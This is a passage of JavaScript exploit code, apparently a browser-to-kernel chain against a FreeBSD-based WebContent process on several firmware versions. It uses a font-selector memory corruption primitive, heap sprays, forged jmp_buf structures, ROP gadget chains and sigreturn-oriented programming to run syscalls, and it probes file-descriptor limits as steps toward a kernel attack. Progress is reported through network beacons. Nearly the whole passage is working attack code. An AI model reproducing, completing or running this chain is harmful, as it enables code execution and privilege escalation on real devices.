    fr_sync_write_pair(wtest_addr % 4294967296, Math.floor(wtest_addr / 4294967296), 0x3b, 0x123, 'STAGE-WTEST');
    beacon(
      'STAGE-WTEST',
      `addr=0x${hex64(wtest_addr)}|from=0x${hex32(stage_view.getUint32(STAGE_GRAPH + 0x100, true))}|to=0x${hex32(stage_view.getUint32(STAGE_GRAPH + 0x104, true))}`,
    );
    // fr_read_memory caches pages; the CF page was read before the P45 writes, so drop the
    // cache to force a fresh P45 page redirect for the readback.
    fr_cache.clear();
    const clients_check = read_memory(cf + 0x58, 16, 'CF_CLIENTS_VERIFY');
    const wired_table = read_qword(clients_check, 0);
    beacon(
      'GRAPH-WIRED',
      `cf=0x${hex64(cf)}|graph=0x${hex64(graph_base)}|table=0x${hex64(wired_table)}|expect=0x${hex64(graph_ptr)}|origTable=0x${hex64(cf_table_orig)}|op=0x${hex32(read_uint32(clients_check, 8))}|max=0x${hex32(read_uint32(clients_check, 12))}|origOp=0x${hex32(cf_op_orig)}|origMax=0x${hex32(cf_max_orig)}`,
    );
    flush_beacons();
    if (wired_table !== graph_ptr) {
      // Further diagnostics: run the same pointer-write helper against the stage buffer, and do a
      // plain pair write at CF+0x58, to separate mechanism from target.
      const sptr_addr = stage.backing + STAGE_GRAPH + 0x108;
      fr_sync_write_pointer(sptr_addr % 4294967296, Math.floor(sptr_addr / 4294967296), graph_ptr % 4294967296, Math.floor(graph_ptr / 4294967296), 'STAGE-WPTR');
      const sptr_seen = stage_view.getUint32(STAGE_GRAPH + 0x108, true) + stage_view.getUint32(STAGE_GRAPH + 0x10c, true) * 4294967296;
      beacon('STAGE-WPTR', `addr=0x${hex64(sptr_addr)}|v=0x${hex64(sptr_seen)}|exp=0x${hex64(graph_ptr)}`);
      fr_sync_write_pair(cf_ptr_lo, cf_ptr_hi, 0x1234, 0x5678, 'CF-WTEST');
      fr_cache.clear();
      const cfw = read_memory(cf + 0x58, 8, 'CF_WTEST_VERIFY');
      beacon('CF-WTEST', `q=0x${hex64(read_qword(cfw, 0))}`);
      throw new Error('GRAPH_WIRING');
    }
    restore_cf_clients = () => {
      fr_sync_write_pointer(cf_ptr_lo, cf_ptr_hi, cf_table_orig % 4294967296, Math.floor(cf_table_orig / 4294967296), 'CF-RESTORE');
      fr_sync_write_pair(counts_lo, counts_hi, cf_op_orig, cf_max_orig, 'CF-RESTORE-COUNTS');
    };
    // Validate the CSSFontSelector layout against the live real selector (captured this pointer of the
    // real observer wrapper): clients table at +0x68, observer factory at +0x90, callback at +0x98,
    // uniqueId +0xa0, version +0xa4, flags +0xac..+0xae.
    if (fr_real_selector && fr_real_selector.hi) {
      const real_sel = fr_ptr(fr_real_selector.lo, fr_real_selector.hi);
      const rs = read_memory(real_sel + 0x50, 0x80, 'REAL_SEL');
      beacon(
        'REAL-SEL',
        `sel=0x${hex64(real_sel)}|clients=0x${hex64(read_qword(rs, 0x18))}|wImpl=0x${hex64(read_qword(rs, 0x40))}|cb=0x${hex64(read_qword(rs, 0x48))}|id=0x${hex32(read_uint32(rs, 0x50))}|ver=0x${hex32(read_uint32(rs, 0x54))}|b=${rs[0x5c]},${rs[0x5d]},${rs[0x5e]}`,
      );
    }
    const JMPBUF_ORIG = 0x3000;
    const JMPBUF_ROP = 0x3100;
    const JMPBUF_ROP2 = 0x3200;
    const JMPBUF_SIZE = 0xc8;
    const readStageQword = (off) => stage_view.getUint32(off, true) + stage_view.getUint32(off + 4, true) * 4294967296;
    const armGraph = () => {
      arw_handoff.properties_context.setLineDash(FAKE_PROPERTIES);
      configure_map_face(arw_handoff.packed_properties);
      target.family = arw_handoff.family_name;
      pack_callback_graph_stage(STAGE_GRAPH, graph_base, arw_handoff.packed_properties, module, callable);
      stage_write64(stage_view, STAGE_K, targets.ap);
    };
    // All K1 triggers run through this one helper so the setjmp and longjmp calls share
    // the same JS/C stack depth. Only the stage fake graph is repacked between triggers;
    // target/family/property state is configured once before the first trigger.
    let k1Count = 0;
    const triggerK1 = (bufAddr, fnAddr) => {
      k1Count++;
      if (!skipPackOnce) {
        pack_callback_graph_stage(STAGE_GRAPH, graph_base, arw_handoff.packed_properties, module, callable);
        stage_write64(stage_view, STAGE_K, targets.ap);
        stage_write64(stage_view, STAGE_K + 8, bufAddr);
        stage_write64(stage_view, STAGE_K + 16, fnAddr);
      } else {
        skipPackOnce = false;
      }
      target.sizeAdjust = next_size_adjust();
    };
    const forgeJmpbufAt = (dst, rip, rsp) => {
      for (let i = 0; i < JMPBUF_SIZE; i++) stage_raw[dst + i] = stage_raw[JMPBUF_ORIG + i];
      stage_write64(stage_view, dst + 0x00, rip);
      stage_write64(stage_view, dst + 0x10, rsp);
    };
    const forgeJmpbuf = (rip, rsp) => forgeJmpbufAt(JMPBUF_ROP, rip, rsp);
    let phaseQuiet = false;
    let skipPackOnce = false;
    // Fast path: buffer telemetry and let it drain in batches (beacon() flushes
    // the ring when it fills; the step barriers below and settle() flush on
    // demand). Flushing every probe serialized the chain behind a sendBeacon
    // per step; the kernel timing that matters uses p12fdSpin busy-waits, not
    // beacon delivery, so deferring the network send is purely a speedup.
    // boot.original.js keeps the per-step flush for live diagnostics.
    const probePre = (name) => {
      if (phaseQuiet) return;
      checkpoint_write(name, 'pre');
      beacon('PROBE-PRE', name);
    };
    const probePost = (name, extra = '') => {
      if (phaseQuiet) return;
      checkpoint_write(name, 'post', extra);
      beacon('PROBE-POST', extra ? name + '|' + extra : name);
    };

    // Step 1: capture a real FreeBSD jmp_buf via the one-argument K1 wrapper.
    for (let i = 0; i < JMPBUF_SIZE; i++) stage_raw[JMPBUF_ORIG + i] = 0;
    armGraph();
    beacon('SJ-PRE', `buf=0x${hex64(stage.backing + JMPBUF_ORIG)}|setjmp=0x${hex64(targets.setjmp_fn)}|longjmp=0x${hex64(targets.longjmp_fn)}`);
    flush_beacons();
    triggerK1(stage.backing + JMPBUF_ORIG, targets.setjmp_fn);
    let sjRip = readStageQword(JMPBUF_ORIG);
    let sjRsp = readStageQword(JMPBUF_ORIG + 0x10);
    if (!(sjRip >= module && sjRip < module + TEXT_END) || !sjRsp) {
      fr_cache.clear();
      const nativeJmp = read_memory(stage.backing + JMPBUF_ORIG, JMPBUF_SIZE, 'STAGE_JMPBUF');
      for (let i = 0; i < JMPBUF_SIZE; i++) stage_raw[JMPBUF_ORIG + i] = nativeJmp[i];
      sjRip = readStageQword(JMPBUF_ORIG);
      sjRsp = readStageQword(JMPBUF_ORIG + 0x10);
    }
    beacon('SJ-POST', `rip=0x${hex64(sjRip)}|rsp=0x${hex64(sjRsp)}|cw=0x${hex32(stage_view.getUint16(JMPBUF_ORIG + 0x40, true))}|mx=0x${hex32(stage_view.getUint16(JMPBUF_ORIG + 0x44, true))}`);
    flush_beacons();
    if (!(sjRip >= module && sjRip < module + TEXT_END) || !sjRsp) throw new Error('SETJMP_CAPTURE');

    // The FontRanges walk leaves ~100+ MB of reachable spray strings in fr_spray
    // (and canvases in fr_keep). No more P45 writes/read_memory are needed after
    // this point, so drop those references and churn a little to let JSC collect
    // them before the kernel stage maps its donor/scan shms.
    try {
      const releasedSprays = fr_spray.length;
      for (let s = 0; s < fr_spray.length; s++) fr_spray[s].length = 0;
      fr_spray.length = 0;
      for (let s = 0; s < fr_keep.length; s++) fr_keep[s].length = 0;
      fr_keep.length = 0;
      beacon('FR-RELEASE', `sprays=${releasedSprays}`);
      flush_beacons();
    } catch (ignore_release) {}

    // Minimal SROP-only path: skip early diagnostic triggers to avoid the
    // intermittent post-sc-mp+7 crash and shorten the run.
    // 14.00: measured mprotect slot — the 14.22 slot (0x3428) is absent from
    // the 14.00 libkernel cluster; 0x33b8 (= 0x3428 - 0x70, the same shift as
    // the setjmp/longjmp slots) is present in every run with a KASLR-stable
    // page offset (0xb80). 14.00 libkernel stubs keep syscall at +7 (the
    // 7-byte mov rax,imm32 prefix, per the verified lk_umtx_op stub note).
    const mpSlot = (GOT_FW === '14.00' || GOT_FW === '14.10') ? 0x33b8 : (GOT_FW === '14.40' || GOT_FW === '14.42') ? 0x33d0 : 346 * 8 + 1323 * 8; // 0x3428 mprotect (14.22)
    const mpEntry = targets.lkEntries.find((e) => e.slot === mpSlot);
    if (!mpEntry) throw new Error('NO_MPROTECT_ENTRY');

    // Direct SROP via the generic syscall trampoline: invoke syscall 417
    // (sigreturn) with RDI pointing at a fake ucontext in the stage. If the
    // kernel accepts the frame, it restores all GPRs (including RDX) and jumps
    // to mc_rip = mprotect+7, where RAX=0x4a, RDI=page, RSI=0x4000, RDX=3
    // must make mprotect return 0. A sigreturn failure stores RAX in a
    // separate sentinel slot so the two paths are distinguishable.
    const SIGRET_NO = 0x1a1;
    const UC_OFF = 0x6000;
    const SIG_OUTER = 0x5000;
    const SIG_RSP_OFF = 0x7000;
    const SIG_INNER = 0x7400;
    const SIG_CALL_RBP = 0x7808;
    const SIG_RESTORE_RBP = 0x7a08;
    const SIGFAIL_OFF = RESULT_OFF + 0x10;
    const trampoline = mpEntry.value + 7;
    const stage_page = Math.floor(stage.backing / 0x4000) * 0x4000;
    const writeStackTail = (tailOff, resultOff) => {
      stage_write64(stage_view, tailOff + 0x00, targets.pop_rdi);
      stage_write64(stage_view, tailOff + 0x08, stage.backing + resultOff);
      stage_write64(stage_view, tailOff + 0x10, targets.store_rax);
      stage_write64(stage_view, tailOff + 0x18, targets.pop_rdi);
      stage_write64(stage_view, tailOff + 0x20, stage.backing + JMPBUF_ORIG);
      stage_write64(stage_view, tailOff + 0x28, targets.ret);
      stage_write64(stage_view, tailOff + 0x30, targets.longjmp_fn);
    };
    const writeSigTail = (rbpOff, resultOff) => {
      stage_write64(stage_view, rbpOff + 0x00, 0);
      writeStackTail(rbpOff + 0x08, resultOff);
    };
    const setupSigCall = (sysno, arg0, finalGadget = trampoline) => {
      // Outer chain: longjmp(JMPBUF_ROP) -> pop_rdi(JMPBUF_ROP2) -> pop_rsi(sysno)
      // -> ret-sled -> longjmp(JMPBUF_ROP2, sysno). Inner longjmp jumps to pop_rdi
      // which loads RDI=arg0 and returns into the trampoline.
      stage_write64(stage_view, SIG_OUTER + 0x00, targets.pop_rdi);
      stage_write64(stage_view, SIG_OUTER + 0x08, stage.backing + JMPBUF_ROP2);
      stage_write64(stage_view, SIG_OUTER + 0x10, targets.pop_rsi);
      stage_write64(stage_view, SIG_OUTER + 0x18, sysno);
      for (let i = 0; i < 16; i++) stage_write64(stage_view, SIG_OUTER + 0x20 + i * 8, targets.ret);
      stage_write64(stage_view, SIG_OUTER + 0xA0, targets.longjmp_fn);
      forgeJmpbufAt(JMPBUF_ROP, targets.pop_rdi, stage.backing + SIG_OUTER);

      stage_write64(stage_view, SIG_INNER + 0x00, targets.pop_rdi);
      stage_write64(stage_view, SIG_INNER + 0x08, arg0);
      stage_write64(stage_view, SIG_INNER + 0x10, finalGadget);
      for (let i = 0; i < 17; i++) stage_write64(stage_view, SIG_INNER + 0x18 + i * 8, targets.ret);
      writeStackTail(SIG_INNER + 0xA0, SIGFAIL_OFF);
      forgeJmpbufAt(JMPBUF_ROP2, targets.pop_rdi, stage.backing + SIG_INNER);
      stage_write64(stage_view, JMPBUF_ROP2 + 0x18, stage.backing + SIG_CALL_RBP);
    };
    writeSigTail(SIG_CALL_RBP, SIGFAIL_OFF);
    writeSigTail(SIG_RESTORE_RBP, RESULT_OFF);
    // Also populate the RSP-return paths in case the wrapper epilogue uses
    // plain `ret` rather than `leave; ret`.
    for (let i = 0; i < 16; i++) stage_write64(stage_view, SIG_RSP_OFF + i * 8, targets.ret);
    writeStackTail(SIG_RSP_OFF + 0x80, RESULT_OFF);

    // First obtain a genuine ucontext with getcontext (syscall 421/0x1a5):
    // preserves FS/GS base and all platform fields we might not know.
    const probePreWait = (name) => {
      probePre(name);
    };
    // (Early sigcall diagnostics removed; minimal SROP path starts at getcontext.)

    // First obtain a genuine ucontext with getcontext (syscall 421/0x1a5):
    // preserves FS/GS base and all platform fields we might not know.
    for (let i = 0; i < 0x500; i += 8) stage_write64(stage_view, UC_OFF + i, 0);
    seed_result(SIGFAIL_OFF);
    setupSigCall(0x1a5, stage.backing + UC_OFF);
    probePreWait('getcontext');
    triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
    const gtLo = stage_view.getUint32(SIGFAIL_OFF, true);
    const gtHi = stage_view.getUint32(SIGFAIL_OFF + 4, true);
    const gtFlags = readStageQword(UC_OFF + 0xD0);
    const gtRip = readStageQword(UC_OFF + 0xE0);
    const gtCs = readStageQword(UC_OFF + 0xE8);
    const gtRflags = readStageQword(UC_OFF + 0xF0);
    const gtRsp = readStageQword(UC_OFF + 0xF8);
    const gtSs = readStageQword(UC_OFF + 0x100);
    const gtLen = readStageQword(UC_OFF + 0x108);
    const gtFp = readStageQword(UC_OFF + 0x110);
    const gtFsb = readStageQword(UC_OFF + 0x480);
    const gtGsb = readStageQword(UC_OFF + 0x488);
    probePost(
      'getcontext',
      `ret=0x${hex32(gtHi)}${hex32(gtLo)}|flags=0x${hex64(gtFlags)}|rip=0x${hex64(gtRip)}|cs=0x${hex64(gtCs)}|rfl=0x${hex64(gtRflags)}|rsp=0x${hex64(gtRsp)}|ss=0x${hex64(gtSs)}|len=0x${hex64(gtLen)}|fp=0x${hex64(gtFp)}|fsb=0x${hex64(gtFsb)}|gsb=0x${hex64(gtGsb)}`,
    );
    if (gtLo !== 0 || gtHi !== 0) {
      verdict('GETCONTEXT_FAIL|ret=0x' + hex32(gtHi) + hex32(gtLo), 'fail');
      return;
    }
    const uc_backup = stage_raw.slice(UC_OFF, UC_OFF + 0x500);

    // Dense W^X/NX: mprotect RX/RWX (-1) and execution of the verified
    // MAP_FIXED page both fail. Pivot to SROP syscalls instead of shellcode.
    // Test pointer-taking syscalls: open("/dev/zero") -> read(16) -> close(fd).
    // Kernel attack: physhm flag path -> ftruncate -> mmap(PROT_READ|0x10)
    // MAP_FIXED into a free, page-aligned stage page; then read from JS.
    const reset_srop = () => {
      for (let i = 0; i < 16; i++) stage_write64(stage_view, SIG_RSP_OFF + i * 8, targets.ret);
      writeStackTail(SIG_RSP_OFF + 0x80, RESULT_OFF);
      writeSigTail(SIG_CALL_RBP, SIGFAIL_OFF);
      writeSigTail(SIG_RESTORE_RBP, RESULT_OFF);
      for (let i = 0; i < uc_backup.length; i++) stage_raw[UC_OFF + i] = uc_backup[i];
      stage_write64(stage_view, UC_OFF + 0x88, stage.backing + SIG_RESTORE_RBP);
      stage_write64(stage_view, UC_OFF + 0xE0, trampoline);
      stage_write64(stage_view, UC_OFF + 0xF8, stage.backing + SIG_RSP_OFF);
      stage_write64(stage_view, UC_OFF + 0x110, 0x10000);
      stage_write64(stage_view, UC_OFF + 0x48, 0);
      stage_write64(stage_view, UC_OFF + 0x50, 0);
      stage_write64(stage_view, UC_OFF + 0x58, 0);
      stage_write64(stage_view, UC_OFF + 0x60, 0); // rcx -> r10 by syscall stub
      stage_write64(stage_view, UC_OFF + 0x68, 0); // r8
      stage_write64(stage_view, UC_OFF + 0x70, 0); // r9
      stage_write64(stage_view, UC_OFF + 0x90, 0); // r10
    };

    // POC 12 reachability (14.20 WebContent): shm_open -> ftruncate -> mmap
    // MAP_PRIVATE with PROT_GPU_READ -> mlock -> mprotect(CPU RW + GPU_R) ->
    // open /dev/gc. No GPU submit/DMA yet; first prove the needed surface.
    const P12_PATH_OFF = 0x11000;
    const p12_gc_path = '/dev/gc';
    for (let i = 0; i < p12_gc_path.length; i++) stage_raw[P12_PATH_OFF + i] = p12_gc_path.charCodeAt(i);
    stage_raw[P12_PATH_OFF + p12_gc_path.length] = 0;

    const p12_frame = (sysno, a0, a1, a2, a3, a4, a5) => {
      reset_srop();
      stage_write64(stage_view, UC_OFF + 0x48, a0);
      stage_write64(stage_view, UC_OFF + 0x50, a1);
      stage_write64(stage_view, UC_OFF + 0x58, a2);
      stage_write64(stage_view, UC_OFF + 0x60, a3 === undefined ? 0 : a3);
      stage_write64(stage_view, UC_OFF + 0x90, a3 === undefined ? 0 : a3);
      stage_write64(stage_view, UC_OFF + 0x68, a4 === undefined ? 0 : a4);
      stage_write64(stage_view, UC_OFF + 0x70, a5 === undefined ? 0 : a5);
      stage_write64(stage_view, UC_OFF + 0x78, sysno);
    };

if (false) {
// ==== Session 100: poll(nfds) maxfilesperproc + large malloc probe ====
const PL_BASE = 0x8000;
for (let i = 0; i < 10000 * 8; i += 8) stage_write64(stage_view, PL_BASE + i, 0);
p12_frame(209, stage.backing + PL_BASE, 1536, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
probePreWait('pl-1536'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const pl1H = stage_view.getUint32(RESULT_OFF + 4, true), pl1L = stage_view.getUint32(RESULT_OFF, true);
probePost('pl-1536', `rv=0x${hex32(pl1H)}${hex32(pl1L)}`);
p12_frame(209, stage.backing + PL_BASE, 2048, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
probePreWait('pl-2048'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const pl2H = stage_view.getUint32(RESULT_OFF + 4, true), pl2L = stage_view.getUint32(RESULT_OFF, true);
probePost('pl-2048', `rv=0x${hex32(pl2H)}${hex32(pl2L)}`);
p12_frame(209, stage.backing + PL_BASE, 4096, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
probePreWait('pl-4096'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const pl3H = stage_view.getUint32(RESULT_OFF + 4, true), pl3L = stage_view.getUint32(RESULT_OFF, true);
probePost('pl-4096', `rv=0x${hex32(pl3H)}${hex32(pl3L)}`);
p12_frame(209, stage.backing + PL_BASE, 8192, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
probePreWait('pl-8192'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const pl4H = stage_view.getUint32(RESULT_OFF + 4, true), pl4L = stage_view.getUint32(RESULT_OFF, true);
probePost('pl-8192', `rv=0x${hex32(pl4H)}${hex32(pl4L)}`);
p12_frame(209, stage.backing + PL_BASE, 10000, 0, 0, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
probePreWait('pl-10000'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const pl5H = stage_view.getUint32(RESULT_OFF + 4, true), pl5L = stage_view.getUint32(RESULT_OFF, true);
probePost('pl-10000', `rv=0x${hex32(pl5H)}${hex32(pl5L)}`);
verdict(`PL_BOUND|1536=0x${hex32(pl1H)}${hex32(pl1L)}|2048=0x${hex32(pl2H)}${hex32(pl2L)}|4096=0x${hex32(pl3H)}${hex32(pl3L)}|8192=0x${hex32(pl4H)}${hex32(pl4L)}|10000=0x${hex32(pl5H)}${hex32(pl5L)}`, 'pass');
return;

// ==== Session 100: fcntl(F_DUPFD) maxfd boundary probe ====
 // ==== Session 100: fcntl(F_DUPFD) maxfd boundary probe ====
 if (false) {
 const FB_PIPE = 0x8f00;
 for (let i = 0; i < 16; i += 8) stage_write64(stage_view, FB_PIPE + i, 0);
 p12_frame(687, stage.backing + FB_PIPE, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('fb-pipe2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const fbPipeL = stage_view.getUint32(RESULT_OFF, true), fbPipeH = stage_view.getUint32(RESULT_OFF + 4, true);
 const fbFd = stage_view.getInt32(FB_PIPE, true);
 probePost('fb-pipe2', `rv=0x${hex32(fbPipeH)}${hex32(fbPipeL)}|fd=0x${hex32(fbFd)}`);
 if (fbPipeH !== 0 || fbPipeL !== 0 || fbFd < 0) { verdict('FB_PIPE_FAIL', 'fail'); return; }

 p12_frame(92, fbFd, 3, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('fb-getfl'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const fbgH = stage_view.getUint32(RESULT_OFF + 4, true), fbgL = stage_view.getUint32(RESULT_OFF, true);
 probePost('fb-getfl', `rv=0x${hex32(fbgH)}${hex32(fbgL)}`);
 p12_frame(92, fbFd, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('fb-fc0'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const fb0H = stage_view.getUint32(RESULT_OFF + 4, true), fb0L = stage_view.getUint32(RESULT_OFF, true);
 probePost('fb-fc0', `rv=0x${hex32(fb0H)}${hex32(fb0L)}`);
 p12_frame(92, fbFd, 0, 1510, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('fb-fc1510'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const fbaH = stage_view.getUint32(RESULT_OFF + 4, true), fbaL = stage_view.getUint32(RESULT_OFF, true);
 probePost('fb-fc1510', `rv=0x${hex32(fbaH)}${hex32(fbaL)}`);
 p12_frame(92, fbFd, 0, 1535, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('fb-fc1535'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const fbbH = stage_view.getUint32(RESULT_OFF + 4, true), fbbL = stage_view.getUint32(RESULT_OFF, true);
 probePost('fb-fc1535', `rv=0x${hex32(fbbH)}${hex32(fbbL)}`);
 p12_frame(92, fbFd, 0, 1536, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('fb-fc1536'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const fb1H = stage_view.getUint32(RESULT_OFF + 4, true), fb1L = stage_view.getUint32(RESULT_OFF, true);
 probePost('fb-fc1536', `rv=0x${hex32(fb1H)}${hex32(fb1L)}`);
 verdict(`FB_BOUND|getfl=0x${hex32(fbgH)}${hex32(fbgL)}|fc0=0x${hex32(fb0H)}${hex32(fb0L)}|fc1510=0x${hex32(fbaH)}${hex32(fbaL)}|fc1535=0x${hex32(fbbH)}${hex32(fbbL)}|fc1536=0x${hex32(fb1H)}${hex32(fb1L)}`, 'pass');
 return;
 }

 // ==== Session 100: MotoSquid-style raw dup() fd-table growth ====
 // ==== Session 100: MotoSquid-style raw dup() fd-table growth ====
 const DG_PIPE = 0x9000;
 for (let i = 0; i < 16; i += 8) stage_write64(stage_view, DG_PIPE + i, 0);
 p12_frame(687, stage.backing + DG_PIPE, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('dg-pipe2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const dgPipeL = stage_view.getUint32(RESULT_OFF, true);
 const dgPipeH = stage_view.getUint32(RESULT_OFF + 4, true);
 const dgFd = stage_view.getInt32(DG_PIPE, true);
 probePost('dg-pipe2', `rv=0x${hex32(dgPipeH)}${hex32(dgPipeL)}|fd=0x${hex32(dgFd)}`);
 if (dgPipeH !== 0 || dgPipeL !== 0 || dgFd < 0) {
   verdict(`DG_PIPE_FAIL|rv=0x${hex32(dgPipeH)}${hex32(dgPipeL)}|fd=0x${hex32(dgFd)}`, 'fail');
   return;
 }

 const DG_CHAIN = 0x10000;
 const DG_DUPS = 1500;
 const DG_ROUNDS = 6;
 let dgPos = DG_CHAIN;
 const dgPush = (v) => { stage_write64(stage_view, dgPos, v); dgPos += 8; };
 dgPush(targets.pop_rax);
 dgPush(41);
 for (let i = 0; i < DG_DUPS; i++) {
   dgPush(targets.pop_rdi);
   dgPush(dgFd);
   dgPush(trampoline);
   if (i + 1 < DG_DUPS) {
     dgPush(targets.pop_rax);
     dgPush(41);
   }
 }
 dgPush(targets.pop_rdi); dgPush(stage.backing + RESULT_OFF);
 dgPush(targets.store_rax);
 dgPush(targets.pop_rdi); dgPush(stage.backing + JMPBUF_ORIG);
 dgPush(targets.ret); dgPush(targets.longjmp_fn);
 if (dgPos > 0x1ff80) {
   verdict(`DG_CHAIN_OVERFLOW|pos=0x${hex32(dgPos)}`, 'fail');
   return;
 }
 probePost('dg-chain', `dups=${DG_DUPS}|rounds=${DG_ROUNDS}|qwords=${(dgPos - DG_CHAIN) / 8}|end=0x${hex32(dgPos)}|fd=0x${hex32(dgFd)}`);

 forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + DG_CHAIN);
 let dgLastL = 0xffffffff, dgLastH = 0xffffffff;
 probePreWait('dg-round1'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 dgLastL = stage_view.getUint32(RESULT_OFF, true); dgLastH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-round1', `last=0x${hex32(dgLastH)}${hex32(dgLastL)}`);
 p12_frame(41, dgFd, 0, 0, 0, 0, 0);
 seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF);
 setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
 probePreWait('dg-check1'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const dgChkL = stage_view.getUint32(RESULT_OFF, true), dgChkH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-check1', `next=0x${hex32(dgChkH)}${hex32(dgChkL)}`);
 if (!(dgChkH === 0 && dgChkL >= 0 && dgChkL < 0x80000000)) {
   verdict(`DG_FD_LIMIT|last1=0x${hex32(dgLastH)}${hex32(dgLastL)}|next=0x${hex32(dgChkH)}${hex32(dgChkL)}`, 'fail');
   return;
 }
 let dgSPos = DG_CHAIN;
 const dgSPush = (v) => { stage_write64(stage_view, dgSPos, v); dgSPos += 8; };
 dgSPush(targets.pop_rax); dgSPush(41);
 for (let i = 0; i < 10; i++) {
   dgSPush(targets.pop_rdi); dgSPush(dgFd); dgSPush(trampoline);
   if (i + 1 < 10) { dgSPush(targets.pop_rax); dgSPush(41); }
 }
 dgSPush(targets.pop_rdi); dgSPush(stage.backing + RESULT_OFF);
 dgSPush(targets.store_rax);
 dgSPush(targets.pop_rdi); dgSPush(stage.backing + JMPBUF_ORIG);
 dgSPush(targets.ret); dgSPush(targets.longjmp_fn);
 forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + DG_CHAIN);
 probePreWait('dg-round2s'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const dgSL = stage_view.getUint32(RESULT_OFF, true), dgSH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-round2s', `last=0x${hex32(dgSH)}${hex32(dgSL)}`);
 verdict(`DG_SMALL2|after_check=0x${hex32(dgChkH)}${hex32(dgChkL)}|last=0x${hex32(dgSH)}${hex32(dgSL)}|qwords=${(dgSPos - DG_CHAIN) / 8}`, (dgSH === 0 && dgSL >= dgChkL && dgSL < 0x80000000) ? 'pass' : 'fail');
 return;
 forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + DG_CHAIN);
 probePreWait('dg-round2'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 dgLastL = stage_view.getUint32(RESULT_OFF, true); dgLastH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-round2', `last=0x${hex32(dgLastH)}${hex32(dgLastL)}`);
 forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + DG_CHAIN);
 probePreWait('dg-round3'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 dgLastL = stage_view.getUint32(RESULT_OFF, true); dgLastH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-round3', `last=0x${hex32(dgLastH)}${hex32(dgLastL)}`);
 forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + DG_CHAIN);
 probePreWait('dg-round4'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 dgLastL = stage_view.getUint32(RESULT_OFF, true); dgLastH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-round4', `last=0x${hex32(dgLastH)}${hex32(dgLastL)}`);
 forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + DG_CHAIN);
 probePreWait('dg-round5'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 dgLastL = stage_view.getUint32(RESULT_OFF, true); dgLastH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-round5', `last=0x${hex32(dgLastH)}${hex32(dgLastL)}`);
 forgeJmpbufAt(JMPBUF_ROP, targets.pop_rax, stage.backing + DG_CHAIN);
 probePreWait('dg-round6'); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 dgLastL = stage_view.getUint32(RESULT_OFF, true); dgLastH = stage_view.getUint32(RESULT_OFF + 4, true);
 probePost('dg-round6', `last=0x${hex32(dgLastH)}${hex32(dgLastL)}`);
